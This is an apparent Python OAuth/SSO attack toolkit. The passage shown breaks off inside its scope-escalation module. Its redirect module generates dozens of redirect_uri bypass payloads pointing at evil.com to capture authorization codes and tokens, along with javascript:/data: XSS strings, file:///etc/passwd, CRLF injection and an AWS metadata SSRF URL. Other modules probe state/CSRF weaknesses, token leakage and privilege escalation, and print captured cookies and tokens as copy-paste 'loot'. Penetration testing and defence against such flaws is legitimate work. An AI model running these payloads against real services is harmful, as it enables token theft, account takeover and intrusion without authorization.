#!/usr/bin/env python3
"""\nOAuth/SSO Security Testing Toolkit v1.0
For authorized security testing only.

Modules:
  1. redirect   — Open redirect testing in OAuth flows (50+ redirect_uri bypass patterns)
  2. statecheck — CSRF via missing/weak state parameter
  3. tokenleak  — Token leakage detection (Referer, fragments, errors, implicit flow)
  4. scopeesc   — Scope escalation / privilege abuse
  5. exchange   — Authorization code attacks (reuse, injection, PKCE bypass)
  6. ssrf       — SSRF via OAuth callbacks and token endpoints
  7. miscconfig — OAuth misconfiguration scanner (.well-known, grant types, CORS, PKCE)

Usage:
  python3 oauth_bypass.py redirect --url https://target.com/oauth/authorize --client-id CLIENTID --redirect-uri https://legit.com/callback
  python3 oauth_bypass.py statecheck --url https://target.com/oauth/authorize --client-id CLIENTID --redirect-uri https://legit.com/callback
  python3 oauth_bypass.py tokenleak --url https://target.com/oauth/authorize --client-id CLIENTID --redirect-uri https://legit.com/callback
  python3 oauth_bypass.py scopeesc --url https://target.com/oauth/authorize --client-id CLIENTID --redirect-uri https://legit.com/callback
  python3 oauth_bypass.py exchange --url https://target.com/oauth/token --client-id CLIENTID --code AUTH_CODE
  python3 oauth_bypass.py ssrf --url https://target.com/.well-known/openid-configuration
  python3 oauth_bypass.py miscconfig --url https://target.com
"""

import argparse
import sys
import json
import time
import re
import hashlib
import secrets
import base64
from typing import Optional, List, Dict, Any
from urllib.parse import urljoin, urlparse, parse_qs, urlencode, quote, unquote

try:
    import requests
    from requests.adapters import HTTPAdapter
    from urllib3.util.retry import Retry
except ImportError:
    print("[!] requests not installed. Run: pip3 install requests --break-system-packages")
    sys.exit(1)

# ──────────────────────────────────────────────
# Colors
# ──────────────────────────────────────────────
class C:
    R = "\033[91m"
    G = "\033[92m"
    Y = "\033[93m"
    B = "\033[94m"
    M = "\033[95m"
    W = "\033[97m"
    D = "\033[90m"
    X = "\033[0m"

BANNER = f"""{C.M}╔══════════════════════════════════════════╗
║  OAuth/SSO Security Testing Toolkit v1.0 ║
║  For authorized testing only             ║
╚══════════════════════════════════════════╝{C.X}
"""

SEVERITY_COLORS = {
    "critical": C.R,
    "high": C.R,
    "medium": C.Y,
    "low": C.B,
    "info": C.D,
}


# ──────────────────────────────────────────────
# Shared helpers (matching existing toolkit style)
# ──────────────────────────────────────────────
def build_session(cookies=None, headers=None, proxy=None):
    s = requests.Session()
    retry = Retry(total=2, backoff_factor=0.3, status_forcelist=[502, 503])
    adapter = HTTPAdapter(max_retries=retry)
    s.mount("http://", adapter)
    s.mount("https://", adapter)
    s.headers.update({
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
                      "(KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36",
        "Accept": "application/json, text/html, */*",
        "Accept-Language": "en-US,en;q=0.9",
    })
    if headers:
        s.headers.update(headers)
    if cookies:
        s.cookies.update(cookies)
    if proxy:
        s.proxies = {"http": proxy, "https": proxy}
    return s


def parse_cookies(cookie_str):
    if not cookie_str:
        return {}
    cookies = {}
    for pair in cookie_str.split(";"):
        pair = pair.strip()
        if "=" in pair:
            k, v = pair.split("=", 1)
            cookies[k.strip()] = v.strip()
    return cookies


def parse_headers(header_list):
    if not header_list:
        return {}
    headers = {}
    for h in header_list:
        if ":" in h:
            k, v = h.split(":", 1)
            headers[k.strip()] = v.strip()
    return headers


def detect_success(resp, success_text=None, fail_text=None):
    """Heuristic success detection."""
    if success_text and success_text.lower() in resp.text.lower():
        return True
    if fail_text and fail_text.lower() in resp.text.lower():
        return False
    if resp.status_code in (301, 302, 303) and resp.headers.get("Location"):
        loc = resp.headers["Location"].lower()
        if any(w in loc for w in ["dashboard", "home", "account", "profile", "welcome"]):
            return True
    body = resp.text.lower()
    fail_indicators = ["invalid", "unauthorized", "forbidden", "denied",
                       "error", "not found", "bad request", "expired"]
    if any(f in body for f in fail_indicators):
        return False
    success_indicators = ["success", "welcome", "authenticated", "logged in",
                          "dashboard", "data", "result"]
    if resp.status_code in (200, 201) and any(s in body for s in success_indicators):
        return True
    if resp.status_code in (200, 201, 204):
        return True
    if resp.status_code in (401, 403):
        return False
    return None


def extract_cookies(resp):
    """Extract cookies/tokens from Set-Cookie headers AND JSON body."""
    loot = {}
    try:
        raw_cookies = resp.raw.headers.getlist("Set-Cookie") if hasattr(resp.raw.headers, 'getlist') else []
    except Exception:
        raw_cookies = []
    if not raw_cookies and resp.headers.get("Set-Cookie"):
        raw_cookies = [resp.headers.get("Set-Cookie")]
    for cookie_header in raw_cookies:
        parts = cookie_header.split(";")[0]
        if "=" in parts:
            k, v = parts.split("=", 1)
            loot[k.strip()] = v.strip()
    for k, v in resp.cookies.items():
        loot[k] = v
    try:
        data = resp.json() if isinstance(resp.text, str) and resp.text.strip() else {}
        if isinstance(data, dict):
            token_keys = ["token", "access_token", "auth_token", "session_token",
                          "jwt", "bearer", "refresh_token", "id_token", "csrf",
                          "session_id", "sid", "api_key", "code"]
            for key, value in data.items():
                if key.lower() in token_keys and isinstance(value, str):
                    loot[key] = value
                elif key.lower() == "cookies" and isinstance(value, dict):
                    loot.update(value)
                elif key.lower() in ("session", "auth", "credentials") and isinstance(value, dict):
                    loot.update(value)
    except (json.JSONDecodeError, ValueError, AttributeError):
        pass
    return loot


def print_loot(loot, label="CAPTURED"):
    """Print extracted cookies/tokens in a copyable format."""
    if not loot:
        return
    print(f"{C.G}[+] ══════ {label} — COOKIES & TOKENS ══════{C.X}")
    for k, v in loot.items():
        print(f"{C.G}    {k}={v}{C.X}")
    cookie_str = "; ".join(f"{k}={v}" for k, v in loot.items())
    print(f"{C.G}[+] Cookie header (copy-paste):{C.X}")
    print(f"{C.G}    {cookie_str}{C.X}")


def save_output(data, output_path):
    if not output_path:
        return
    try:
        with open(output_path, "w") as f:
            json.dump(data, f, indent=2, default=str)
        print(f"{C.G}[+] Results saved to {output_path}{C.X}")
    except Exception as e:
        print(f"{C.R}[!] Failed to save output: {e}{C.X}")


def print_finding(severity, title, detail=""):
    """Print a finding with severity coloring."""
    color = SEVERITY_COLORS.get(severity, C.D)
    sev = severity.upper()
    print(f"  {color}[{sev:8s}] {title}{C.X}")
    if detail:
        print(f"  {C.D}           {detail}{C.X}")


def pkce_challenge(verifier):
    """Generate S256 PKCE code_challenge from verifier."""
    digest = hashlib.sha256(verifier.encode()).digest()
    return base64.urlsafe_b64encode(digest).rstrip(b"=").decode()


# ======================================================================
# MODULE 1: redirect — Open Redirect Testing in OAuth Flows
# ======================================================================

def generate_redirect_payloads(legit_uri):
    """Generate 50+ redirect_uri bypass patterns."""
    parsed = urlparse(legit_uri)
    legit_host = parsed.hostname or "legit.com"
    legit_scheme = parsed.scheme or "https"
    evil = "evil.com"

    payloads = [
        # Basic redirects
        (f"https://{evil}", "direct evil domain"),
        (f"http://{evil}", "http evil domain"),
        (f"//{evil}", "protocol-relative evil"),

        # Subdomain tricks
        (f"https://{legit_host}.{evil}", "legit as subdomain of evil"),
        (f"https://{evil}.{legit_host}", "evil as subdomain of legit"),
        (f"https://{legit_host}@{evil}", "@-based redirect to evil"),
        (f"https://{evil}%40{legit_host}", "url-encoded @ redirect"),
        (f"https://{legit_host}%2F@{evil}", "encoded slash + @"),

        # Path traversal
        (legit_uri + "/../redirect?url=https://" + evil, "path traversal with redirect param"),
        (legit_uri + "/..;/redirect?url=https://" + evil, "path traversal semicolon bypass"),
        (legit_uri + "/../../../../etc/passwd", "deep path traversal"),
        (legit_uri + "/%2e%2e/evil", "encoded dot-dot traversal"),
        (legit_uri + "/..%252f..%252f", "double-encoded traversal"),

        # Fragment injection
        (legit_uri + "#@" + evil, "fragment injection with @"),
        (legit_uri + "#" + f"https://{evil}", "fragment with full URL"),
        (f"https://{evil}#{legit_uri}", "evil URL with legit fragment"),

        # Parameter pollution
        (legit_uri + "?" + f"redirect_uri=https://{evil}", "param pollution via query"),
        (legit_uri + "&redirect_uri=" + f"https://{evil}", "param pollution ampersand"),
        (legit_uri + "%26redirect_uri%3dhttps://" + evil, "encoded param pollution"),

        # URL encoding bypasses
        (f"https://{evil}%00.{legit_host}", "null byte domain bypass"),
        (f"https://{evil}%0d%0a.{legit_host}", "CRLF domain bypass"),
        (f"https://{quote(f'https://{evil}', safe='')}", "fully encoded evil URL"),
        (f"https://%65%76%69%6c%2e%63%6f%6d", "hex-encoded evil.com"),
        (f"https://{evil}%23.{legit_host}", "encoded hash bypass"),
        (f"https://{evil}%3F.{legit_host}", "encoded question mark"),

        # Null byte injection
        (legit_uri + "%00https://" + evil, "null byte before evil"),
        (legit_uri + "\x00https://" + evil, "raw null byte"),
        (f"https://{legit_host}%00@{evil}", "null byte with @"),

        # Protocol downgrade
        (legit_uri.replace("https://", "http://"), "protocol downgrade https→http"),
        (f"javascript:alert(document.domain)//", "javascript: protocol"),
        (f"data:text/html,<script>alert(1)</script>", "data: protocol"),
        (f"file:///etc/passwd", "file: protocol"),

        # Case manipulation
        (legit_uri.replace("https://", "HTTPS://"), "uppercase scheme"),
        (legit_uri.replace("https://", "hTtPs://"), "mixed case scheme"),
        (f"https://{legit_host.upper()}", "uppercase hostname"),

        # Backslash tricks
        (f"https://{evil}\\@{legit_host}", "backslash before @"),
        (f"https://{legit_host}\\@{evil}", "backslash redirect"),
        (f"/\\{evil}", "backslash protocol-relative"),
        (f"\\\\{evil}", "double backslash UNC-style"),

        # IDN / Homograph
        (f"https://{legit_host.replace('l', '1')}", "homograph l→1"),
        (f"https://{legit_host.replace('o', '0')}", "homograph o→0"),

        # Whitespace tricks
        (f" https://{evil}", "leading space"),
        (f"\thttps://{evil}", "leading tab"),
        (f"https://{evil}%20", "trailing encoded space"),
        (f"https://{evil}\r\nX-Injected: true", "CRLF header injection"),

        # Wildcard / partial match
        (f"https://{legit_host}.evil.com/callback", "legit host as evil subdomain"),
        (f"https://not{legit_host}/callback", "prefixed legit host"),
        (f"https://{legit_host}evil.com/callback", "concatenated evil"),
        (f"https://{legit_host[:-4]}.evil.com", "partial hostname match"),

        # Port tricks
        (f"https://{legit_host}:443@{evil}", "port + @ redirect"),
        (f"https://{evil}:443", "evil with standard port"),
        (f"https://{legit_host}:8443", "non-standard port"),

        # Localhost / internal
        (f"http://127.0.0.1/callback", "localhost redirect"),
        (f"http://[::1]/callback", "IPv6 localhost redirect"),
        (f"http://0.0.0.0/callback", "all-interfaces redirect"),
        (f"http://169.254.169.254/latest/meta-data/", "AWS metadata SSRF via redirect"),
    ]
    return payloads


def cmd_redirect(args):
    print(f"{C.B}[*] OAuth Open Redirect Testing{C.X}")
    print(f"{C.D}    Authorization URL: {args.url}")
    print(f"    Client ID:         {args.client_id}")
    print(f"    Legit redirect:    {args.redirect_uri}{C.X}\n")

    session = build_session(
        cookies=parse_cookies(args.cookies),
        headers=parse_headers(args.header),
        proxy=args.proxy
    )

    results = {"url": args.url, "client_id": args.client_id,
               "legit_redirect": args.redirect_uri, "findings": []}

    payloads = generate_redirect_payloads(args.redirect_uri)

    # Step 1: Baseline with legit redirect_uri
    print(f"{C.Y}[*] Step 1: Baseline request with legitimate redirect_uri...{C.X}\n")

    params = {
        "response_type": args.response_type,
        "client_id": args.client_id,
        "redirect_uri": args.redirect_uri,
        "scope": args.scope,
        "state": secrets.token_urlsafe(16),
    }

    try:
        baseline = session.get(args.url, params=params, timeout=args.timeout, allow_redirects=False)
        print(f"  {C.W}[*] Baseline: Status={baseline.status_code} Len={len(baseline.text)}{C.X}")
        if baseline.headers.get("Location"):
            print(f"  {C.D}    Location: {baseline.headers['Location'][:120]}{C.X}")
        baseline_status = baseline.status_code
        baseline_len = len(baseline.text)
        loot = extract_cookies(baseline)
        if loot:
            print_loot(loot, "BASELINE LOOT")
    except requests.exceptions.RequestException as e:
        print(f"  {C.R}[!] Baseline failed: {e}{C.X}")
        baseline_status = 0
        baseline_len = 0

    # Step 2: Test redirect_uri bypass payloads
    print(f"{C.Y}[*] Step 2: Testing {len(payloads)} redirect_uri bypass patterns...{C.X}\n")

    for payload_uri, label in payloads:
        params_test = dict(params)
        params_test["redirect_uri"] = payload_uri

        try:
            resp = session.get(args.url, params=params_test, timeout=args.timeout, allow_redirects=False)
            location = resp.headers.get("Location", "")

            # Detect if redirect was accepted
            is_redirect = resp.status_code in (301, 302, 303, 307, 308)
            accepted = False
            if is_redirect and location:
                # Check if redirect goes to our evil domain or includes a code/token
                if "evil.com" in location or "code=" in location or "token=" in location:
                    accepted = True
                if payload_uri.split("?")[0].split("#")[0] in location:
                    accepted = True
            elif resp.status_code == baseline_status and abs(len(resp.text) - baseline_len) < 50:
                # Same behavior as legit redirect — might be accepted
                if resp.status_code in (200,) and "error" not in resp.text.lower():
                    accepted = True

            if accepted:
                color, tag = C.G, "✓ ACCEPTED!"
                finding = {
                    "payload": payload_uri, "label": label,
                    "status": resp.status_code, "location": location,
                    "severity": "high"
                }
                results["findings"].append(finding)
                loot = extract_cookies(resp)
                if loot:
                    print_loot(loot, f"REDIRECT BYPASS LOOT ({label})")
            elif resp.status_code in (400, 403) or "error" in resp.text.lower()[:200]:
                color, tag = C.D, "✗ rejected"
            else:
                color, tag = C.Y, "? check"

            loc_preview = location[:60] + "..." if len(location) > 60 else location
            print(f"  {color}[{tag:12s}] {label:40s} | Status: {resp.status_code} | "
                  f"Loc: {loc_preview}{C.X}")

            if args.verbose and accepted:
                print(f"  {C.G}           Payload: {payload_uri[:100]}{C.X}")

        except requests.exceptions.RequestException as e:
            print(f"  {C.R}[ERROR] {label:40s} | {e}{C.X}")

    # Summary
    print(f"{C.B}{'=' * 60}")
    print(f"  OAUTH REDIRECT BYPASS SUMMARY")
    print(f"{'=' * 60}{C.X}")
    print(f"  Payloads tested:  {len(payloads)}")
    print(f"  Redirects accepted: {len(results['findings'])}")

    if results["findings"]:
        print(f"  {C.G}[+] Accepted redirect patterns:{C.X}")
        for f in results["findings"]:
            print(f"      {C.G}→ {f['label']}: {f['payload'][:80]}{C.X}")
        print_finding("high", "Open redirect in OAuth flow allows token/code theft",
                      "Attacker can steal authorization codes or tokens via redirect_uri manipulation")

    save_output(results, args.output)


# ======================================================================
# MODULE 2: statecheck — CSRF via Missing/Weak State Parameter
# ======================================================================

def cmd_statecheck(args):
    print(f"{C.B}[*] OAuth State Parameter CSRF Testing{C.X}")
    print(f"{C.D}    Authorization URL: {args.url}")
    print(f"    Client ID:         {args.client_id}{C.X}\n")

    session = build_session(
        cookies=parse_cookies(args.cookies),
        headers=parse_headers(args.header),
        proxy=args.proxy
    )

    results = {"url": args.url, "findings": []}

    base_params = {
        "response_type": args.response_type,
        "client_id": args.client_id,
        "redirect_uri": args.redirect_uri,
        "scope": args.scope,
    }

    # Test cases for state parameter manipulation
    state_tests = [
        ("No state parameter", {}),
        ("Empty state", {"state": ""}),
        ("State = null", {"state": "null"}),
        ("State = 0", {"state": "0"}),
        ("State = true", {"state": "true"}),
        ("Short state (1 char)", {"state": "a"}),
        ("Predictable state (123)", {"state": "123"}),
        ("Predictable state (abc)", {"state": "abc"}),
        ("Reused state (static)", {"state": "static_state_value"}),
        ("State with special chars", {"state": "state<script>alert(1)</script>"}),
        ("Very long state (1000 chars)", {"state": "A" * 1000}),
        ("State with CRLF", {"state": "valid\r\nX-Injected: true"}),
        ("Numeric sequential state", {"state": "1"}),
        ("URL-encoded state payload", {"state": quote("https://evil.com")}),
    ]

    print(f"{C.Y}[*] Testing {len(state_tests)} state parameter variations...{C.X}\n")

    # First: test with proper random state for baseline
    proper_state = secrets.token_urlsafe(32)
    baseline_params = {**base_params, "state": proper_state}
    try:
        baseline = session.get(args.url, params=baseline_params, timeout=args.timeout, allow_redirects=False)
        print(f"  {C.W}[BASELINE] Proper random state | Status: {baseline.status_code} | Len: {len(baseline.text)}{C.X}")
        baseline_status = baseline.status_code
        baseline_loc = baseline.headers.get("Location", "")
        if baseline_loc:
            print(f"  {C.D}           Location: {baseline_loc[:120]}{C.X}")
        loot = extract_cookies(baseline)
        if loot:
            print_loot(loot, "BASELINE LOOT")
    except requests.exceptions.RequestException as e:
        print(f"  {C.R}[!] Baseline failed: {e}{C.X}")
        baseline_status = 0
        baseline_loc = ""

    print()

    for test_name, state_param in state_tests:
        params = {**base_params, **state_param}

        try:
            resp = session.get(args.url, params=params, timeout=args.timeout, allow_redirects=False)
            location = resp.headers.get("Location", "")

            # Check if the flow proceeds without state or with weak state
            is_redirect = resp.status_code in (301, 302, 303, 307, 308)
            flow_accepted = False
            state_reflected = False

            if is_redirect and location:
                if "code=" in location or "token=" in location:
                    flow_accepted = True
                # Check if state is in redirect (reflected back)
                if "state=" in location:
                    state_reflected = True
                # Same as baseline behavior = accepted
                if resp.status_code == baseline_status:
                    flow_accepted = True

            elif resp.status_code == baseline_status and resp.status_code == 200:
                if "error" not in resp.text.lower()[:300]:
                    flow_accepted = True

            if flow_accepted and "No state" in test_name:
                color, tag = C.G, "✓ VULN!"
                severity = "high"
                results["findings"].append({
                    "test": test_name, "severity": severity,
                    "detail": "OAuth flow proceeds without state parameter — CSRF possible"
                })
            elif flow_accepted and ("Empty" in test_name or "null" in test_name):
                color, tag = C.G, "✓ VULN!"
                severity = "high"
                results["findings"].append({
                    "test": test_name, "severity": severity,
                    "detail": "OAuth flow accepts empty/null state — CSRF possible"
                })
            elif flow_accepted and "Predictable" in test_name:
                color, tag = C.Y, "! WEAK"
                severity = "medium"
                results["findings"].append({
                    "test": test_name, "severity": severity,
                    "detail": "Server accepts predictable state values — state may not be validated"
                })
            elif flow_accepted and "Reused" in test_name:
                color, tag = C.Y, "! WEAK"
                severity = "medium"
                results["findings"].append({
                    "test": test_name, "severity": severity,
                    "detail": "Static state value accepted — no one-time validation"
                })
            elif flow_accepted:
                color, tag = C.Y, "? check"
            else:
                color, tag = C.D, "✗ rejected"

            state_info = f" | State reflected: {state_reflected}" if is_redirect else ""
            print(f"  {color}[{tag:12s}] {test_name:35s} | Status: {resp.status_code} | "
                  f"Len: {len(resp.text)}{state_info}{C.X}")

            if flow_accepted:
                loot = extract_cookies(resp)
                if loot:
                    print_loot(loot, f"STATE BYPASS LOOT ({test_name})")

        except requests.exceptions.RequestException as e:
            print(f"  {C.R}[ERROR] {test_name:35s} | {e}{C.X}")

    # Test state reuse: send same state twice
    print(f"{C.Y}[*] Testing state nonce reuse (same state value twice)...{C.X}\n")
    reuse_state = secrets.token_urlsafe(16)
    reuse_params = {**base_params, "state": reuse_state}
    for attempt in range(1, 4):
        try:
            resp = session.get(args.url, params=reuse_params, timeout=args.timeout, allow_redirects=False)
            is_ok = resp.status_code == baseline_status
            color = C.G if is_ok and attempt > 1 else C.D
            tag = "✓ accepted" if is_ok else "✗ rejected"
            print(f"  {color}[{tag:12s}] Reuse attempt #{attempt} (state={reuse_state[:16]}...) | "
                  f"Status: {resp.status_code}{C.X}")
            if is_ok and attempt > 1:
                results["findings"].append({
                    "test": f"State nonce reuse (attempt #{attempt})",
                    "severity": "medium",
                    "detail": "Same state value accepted multiple times — no nonce enforcement"
                })
        except requests.exceptions.RequestException as e:
            print(f"  {C.R}[ERROR] Reuse attempt #{attempt} | {e}{C.X}")

    # Summary
    print(f"{C.B}{'=' * 60}")
    print(f"  OAUTH STATE/CSRF SCAN SUMMARY")
    print(f"{'=' * 60}{C.X}")
    print(f"  Tests performed: {len(state_tests) + 3}")
    print(f"  Findings: {len(results['findings'])}")

    for f in results["findings"]:
        color = SEVERITY_COLORS.get(f["severity"], C.D)
        print(f"  {color}[{f['severity'].upper():8s}] {f['test']}: {f['detail']}{C.X}")

    if not results["findings"]:
        print(f"  {C.G}[+] State parameter appears properly validated{C.X}")

    save_output(results, args.output)


# ======================================================================
# MODULE 3: tokenleak — Token Leakage Detection
# ======================================================================

def cmd_tokenleak(args):
    print(f"{C.B}[*] OAuth Token Leakage Detection{C.X}")
    print(f"{C.D}    Authorization URL: {args.url}")
    print(f"    Client ID:         {args.client_id}{C.X}\n")

    session = build_session(
        cookies=parse_cookies(args.cookies),
        headers=parse_headers(args.header),
        proxy=args.proxy
    )

    results = {"url": args.url, "findings": []}

    # Step 1: Test implicit flow (tokens in URL fragment)
    print(f"{C.Y}[*] Step 1: Testing implicit flow (response_type=token)...{C.X}\n")

    implicit_types = [
        ("token", "Implicit flow — access_token in fragment"),
        ("id_token", "Implicit flow — id_token in fragment"),
        ("token id_token", "Implicit flow — both tokens in fragment"),
        ("id_token token", "Implicit flow — reversed order"),
    ]

    for resp_type, label in implicit_types:
        params = {
            "response_type": resp_type,
            "client_id": args.client_id,
            "redirect_uri": args.redirect_uri,
            "scope": args.scope,
            "state": secrets.token_urlsafe(16),
            "nonce": secrets.token_urlsafe(16),
        }

        try:
            resp = session.get(args.url, params=params, timeout=args.timeout, allow_redirects=False)
            location = resp.headers.get("Location", "")

            has_token_in_fragment = "#" in location and (
                "access_token=" in location or "id_token=" in location or "token=" in location
            )
            has_token_in_query = "?" in location and (
                "access_token=" in location.split("#")[0] or
                "token=" in location.split("#")[0]
            )
            flow_accepted = resp.status_code in (301, 302, 303, 307)

            if has_token_in_fragment:
                color, tag = C.G, "✓ TOKEN LEAK!"
                severity = "critical"
                results["findings"].append({
                    "test": label, "severity": severity,
                    "detail": f"Token exposed in URL fragment: {location[:120]}",
                    "location": location
                })
            elif has_token_in_query:
                color, tag = C.G, "✓ TOKEN LEAK!"
                severity = "critical"
                results["findings"].append({
                    "test": label, "severity": severity,
                    "detail": f"Token exposed in query string (worse!): {location[:120]}",
                    "location": location
                })
            elif flow_accepted:
                color, tag = C.Y, "! flow OK"
                results["findings"].append({
                    "test": label, "severity": "medium",
                    "detail": "Implicit flow is enabled (tokens sent to browser)"
                })
            else:
                color, tag = C.D, "✗ disabled"

            print(f"  {color}[{tag:14s}] {label:45s} | Status: {resp.status_code}{C.X}")
            if location and args.verbose:
                print(f"  {C.D}              Location: {location[:120]}{C.X}")

            loot = extract_cookies(resp)
            if loot:
                print_loot(loot, f"IMPLICIT FLOW LOOT ({resp_type})")

        except requests.exceptions.RequestException as e:
            print(f"  {C.R}[ERROR] {label:45s} | {e}{C.X}")

    # Step 2: Test Referer leakage
    print(f"{C.Y}[*] Step 2: Testing Referer header token leakage...{C.X}\n")

    # Simulate a callback URL with token in fragment/query
    fake_callback_urls = [
        (args.redirect_uri + "?code=FAKE_AUTH_CODE_12345", "code in query"),
        (args.redirect_uri + "#access_token=FAKE_TOKEN_12345", "token in fragment"),
        (args.redirect_uri + "?token=FAKE_TOKEN_12345", "token in query param"),
    ]

    # Test if an external resource loaded from callback page would receive token via Referer
    for callback_url, label in fake_callback_urls:
        try:
            # Set Referer to the callback URL with token
            resp = session.get(args.url, headers={"Referer": callback_url},
                              timeout=args.timeout, allow_redirects=False)

            print(f"  {C.Y}[INFO] Referer set to: {label:25s} | Server status: {resp.status_code}{C.X}")
            print(f"  {C.D}       If callback page loads external resources, tokens leak via Referer{C.X}")
            results["findings"].append({
                "test": f"Referer leakage check ({label})",
                "severity": "info",
                "detail": "Verify callback page doesn't load external resources with tokens in URL"
            })

        except requests.exceptions.RequestException as e:
            print(f"  {C.R}[ERROR] {label:25s} | {e}{C.X}")

    # Step 3: Check for tokens in error responses
    print(f"{C.Y}[*] Step 3: Checking for token exposure in error responses...{C.X}\n")

    error_triggers = [
        ({"response_type": "code", "client_id": "INVALID_CLIENT_999",
          "redirect_uri": args.redirect_uri}, "invalid client_id"),
        ({"response_type": "code", "client_id": args.client_id,
          "redirect_uri": "https://evil.com/callback"}, "invalid redirect_uri"),
        ({"response_type": "INVALID", "client_id": args.client_id,
          "redirect_uri": args.redirect_uri}, "invalid response_type"),
        ({"response_type": "code", "client_id": args.client_id,
          "redirect_uri": args.redirect_uri, "scope": "INVALID_SCOPE_XYZ"}, "invalid scope"),
    ]

    token_patterns = [
        r'eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}',  # JWT
        r'access_token["\s:=]+["\']?([A-Za-z0-9_.-]{20,})',
        r'bearer\s+([A-Za-z0-9_.-]{20,})',
        r'client_secret["\s:=]+["\']?([A-Za-z0-9_.-]{8,})',
        r'api[_-]?key["\s:=]+["\']?([A-Za-z0-9_.-]{16,})',
    ]

    for params, label in error_triggers:
        try:
            resp = session.get(args.url, params=params, timeout=args.timeout, allow_redirects=False)
            body = resp.text

            tokens_found = []
            for pattern in token_patterns:
                matches = re.findall(pattern, body, re.I)
                if matches:
                    tokens_found.extend(matches)

            if tokens_found:
                color, tag = C.G, "✓ TOKEN LEAK!"
                results["findings"].append({
                    "test": f"Error response token leak ({label})",
                    "severity": "high",
                    "detail": f"Tokens/secrets found in error response: {tokens_found[:3]}"
                })
            else:
                color, tag = C.D, "✗ clean"

            print(f"  {color}[{tag:14s}] {label:25s} | Status: {resp.status_code} | "
                  f"Tokens found: {len(tokens_found)}{C.X}")

        except requests.exceptions.RequestException as e:
            print(f"  {C.R}[ERROR] {label:25s} | {e}{C.X}")

    # Step 4: Check response headers for token leakage
    print(f"{C.Y}[*] Step 4: Checking response headers for sensitive data...{C.X}\n")

    params = {
        "response_type": args.response_type,
        "client_id": args.client_id,
        "redirect_uri": args.redirect_uri,
        "scope": args.scope,
        "state": secrets.token_urlsafe(16),
    }
    try:
        resp = session.get(args.url, params=params, timeout=args.timeout, allow_redirects=False)
        sensitive_headers = ["X-Request-Id", "X-Trace-Id", "Server", "X-Powered-By",
                            "X-Debug", "X-Runtime", "X-Token"]
        for hdr in sensitive_headers:
            val = resp.headers.get(hdr)
            if val:
                print(f"  {C.Y}[INFO] {hdr}: {val}{C.X}")

        # Check cache headers
        cache_control = resp.headers.get("Cache-Control", "")
        pragma = resp.headers.get("Pragma", "")
        if "no-store" not in cache_control.lower() and "no-cache" not in cache_control.lower():
            print(f"  {C.Y}[! WEAK] Cache-Control missing no-store/no-cache — tokens may be cached{C.X}")
            results["findings"].append({
                "test": "Missing Cache-Control",
                "severity": "medium",
                "detail": f"Cache-Control: {cache_control or 'MISSING'} — OAuth responses should not be cached"
            })
        else:
            print(f"  {C.G}[OK] Cache-Control: {cache_control}{C.X}")

    except requests.exceptions.RequestException as e:
        print(f"  {C.R}[ERROR] Header check failed: {e}{C.X}")

    # Summary
    print(f"{C.B}{'=' * 60}")
    print(f"  TOKEN LEAKAGE SCAN SUMMARY")
    print(f"{'=' * 60}{C.X}")
    print(f"  Findings: {len(results['findings'])}")

    for f in results["findings"]:
        color = SEVERITY_COLORS.get(f["severity"], C.D)
        print(f"  {color}[{f['severity'].upper():8s}] {f['test']}{C.X}")
        print(f"  {C.D}           {f['detail']}{C.X}")

    save_output(results, args.output)


# ======================================================================
# MODULE 4: scopeesc — Scope Escalation / Privilege Abuse
# ======================================================================

def cmd_scopeesc(args):
    print(f"{C.B}[*] OAuth Scope Escalation Testing{C.X}")
    print(f"{C.D}    Authorization URL: {args.url}")
    print(f"    Client ID:         {args.client_id}")
    print(f"    Base scope:        {args.scope}{C.X}\n")

    session = build_session(
        cookies=parse_cookies(args.cookies),
        headers=parse_headers(args.header),
        proxy=args.proxy
    )

    results = {"url": args.url, "findings": []}

    base_params = {
        "response_type": args.response_type,
        "client_id": args.client_id,
        "redirect_uri": args.redirect_uri,
        "state": secrets.token_urlsafe(16),
    }

    # Baseline
    print(f"{C.Y}[*] Step 1: Baseline with authorized scope...{C.X}\n")
    baseline_params = {**base_params, "scope": args.scope}
    try:
        baseline = session.get(args.url, params=baseline_params, timeout=args.timeout, allow_redirects=False)
        print(f"  {C.W}[BASELINE] scope={args.scope} | Status: {baseline.status_code} | "
              f"Len: {len(baseline.text)}{C.X}")
        baseline_status = baseline.status_code
        loot = extract_cookies(baseline)
        if loot:
            print_loot(loot, "BASELINE LOOT")
    except requests.exceptions.RequestException as e:
        print(f"  {C.R}[!] Baseline failed: {e}{C.X}")
        baseline_status = 0

    # Escalation scope payloads
    escalation_scopes = [
        # Admin/privileged scopes
        ("admin", "Admin scope"),
        ("admin:read", "Admin read scope"),
        ("admin:write", "Admin write scope"),
        ("openid profile email admin", "OpenID + admin"),
        ("read write admin delete", "Full CRUD + admin"),

        # Common OAuth scopes
        ("openid", "OpenID scope"),
        ("openid profile email", "Full OpenID scopes"),
        ("read write", "Read + write access"),
        ("read write delete", "Full CRUD access"),
        ("user:email user:follow", "GitHub-style user scopes"),

        # Scope manipulation
        (args.scope + " admin", "Base scope + admin appended"),
        (args.scope + " write", "Base scope + write appended"),
        ("*", "Wildcard scope"),
        ("*:*", "Wildcard with resource"),
        ("all", "All scope"),

        # Cloud provider scopes
        ("https://www.googleapis.com/auth/cloud-platform", "GCP full access"),
        ("https://graph.microsoft.com/.default", "MS Graph default"),
        ("arn:aws:iam::*:role/*", "AWS IAM wildcard"),

        # Scope injection
        (args.scope + "%20admin", "URL-encoded scope separator"),
        (args.scope + "+admin", "Plus-encoded scope separator"),
        (args.scope + "\nadmin", "Newline scope injection"),

        # Empty / missing scope
        ("", "Empty scope"),
        (" ", "Whitespace scope"),
    ]

    print(f"{C.Y}[*] Step 2: Testing {len(escalation_scopes)} scope escalation payloads...{C.X}\n")

    for scope_val, label in escalation_scopes:
        params = {**base_params, "scope": scope_val}
        if scope_val == "":
            params.pop("scope", None)

        try:
            resp = session.get(args.url, params=params, timeout=args.timeout, allow_redirects=False)
            location = resp.headers.get("Location", "")

            # Check if scope was accepted
            is_accepted = resp.status_code == baseline_status
            has_error = "error" in resp.text.lower()[:500] or "invalid_scope" in resp.text.lower()
            scope_in_response = "scope" in location.lower() or "scope" in resp.text.lower()[:500]

            if is_accepted and not has_error:
                # Check if returned scope is actually escalated
                returned_scope = ""
                if "scope=" in location:
                    scope_match = re.search(r'scope=([^&]+)', location)
                    if scope_match:
                        returned_scope = unquote(scope_match.group(1))

                if "admin" in scope_val.lower() or "*" in scope_val:
